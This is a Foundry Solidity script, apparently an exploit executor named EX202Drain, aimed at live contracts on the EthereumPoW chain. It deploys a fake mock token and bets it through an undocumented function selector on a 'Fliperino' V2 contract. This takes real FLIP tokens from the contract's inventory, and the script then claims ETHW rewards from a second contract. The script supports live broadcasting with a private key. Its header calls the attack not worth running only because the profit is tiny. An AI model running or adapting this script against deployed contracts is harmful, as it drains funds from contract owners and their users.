// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "../src/MockTokenFresh.sol";

interface IERC20Y {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}
interface IE124Y {
    function rewards(address) external view returns (uint256);
    function claimReward() external;
}

/// @title EX-202 Fliperino one-call executor (EthereumPoW chain id 10001)
/// @notice NO-GO: max ETHW pool ceiling ~$0.93 and best net ~$0.52; FLIP has no observable exit.
/// Reproduces the fake-token bet that pays 100 FLIP gross (99.9 net) and may accrue E124 ETHW reward.
contract EX202Drain is Script {
    address constant V2   = 0x877929914e9854066FC4f1d4B1db2f8b029FeB79;
    address constant E124 = 0xE124E2f50CdCcccEe8Ec30eF9408Ab6638cB1F9c;
    address constant FLIP = 0x82C0280AE03417c1dFa685a798c9Db193C922F7c;

    function run() external {
        require(block.chainid == 10001, "wrong chain: expected EthereumPoW 10001");
        bool dry = vm.envOr("EXECUTION_DRY_RUN", false);
        address sender;
        if (dry) {
            sender = vm.envOr("SENDER_ADDRESS", address(0x000000000000000000000000000000000000bEEF));
            vm.deal(sender, 1 ether);
            vm.startBroadcast(sender);
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            sender = vm.addr(pk);
            require(sender != address(0), "bad sender");
            vm.startBroadcast(pk);
        }
        uint256 amount = vm.envOr("BET_AMOUNT_WEI", uint256(100e18));
        require(amount >= 10 && amount <= 100e18, "amount bounds");
        uint256 v2FlipBefore = IERC20Y(FLIP).balanceOf(V2);
        require(v2FlipBefore >= amount, "V2 FLIP inventory too low");
        require(E124.balance > 0, "E124 reward pool empty");

        MockTokenFresh mock = new MockTokenFresh();
        uint256 balBefore = IERC20Y(FLIP).balanceOf(sender);
        (bool ok, bytes memory ret) = V2.call(
            abi.encodeWithSelector(bytes4(0x90062da5), address(mock), amount, address(0))
        );
        require(ok, string(ret));
        uint256 flipGain = IERC20Y(FLIP).balanceOf(sender) - balBefore;
        require(flipGain >= amount * 999 / 1000, "unexpected FLIP payout");
        console2.log("MockToken deployed", address(mock));
        console2.log("FLIP gained raw", flipGain);
        console2.log("V2 FLIP remaining", IERC20Y(FLIP).balanceOf(V2));
        uint256 rw = IE124Y(E124).rewards(sender);
        console2.log("E124 rewards(sender)", rw);
        if (rw > 0) {
            IE124Y(E124).claimReward();
            console2.log("E124 claimed ETHW wei", rw);
            console2.log("sender ETHW wei", sender.balance);
        } else {
            console2.log("timestamp residue is winning or no reward accrued; FLIP leg succeeded");
        }
        vm.stopBroadcast();
    }
}
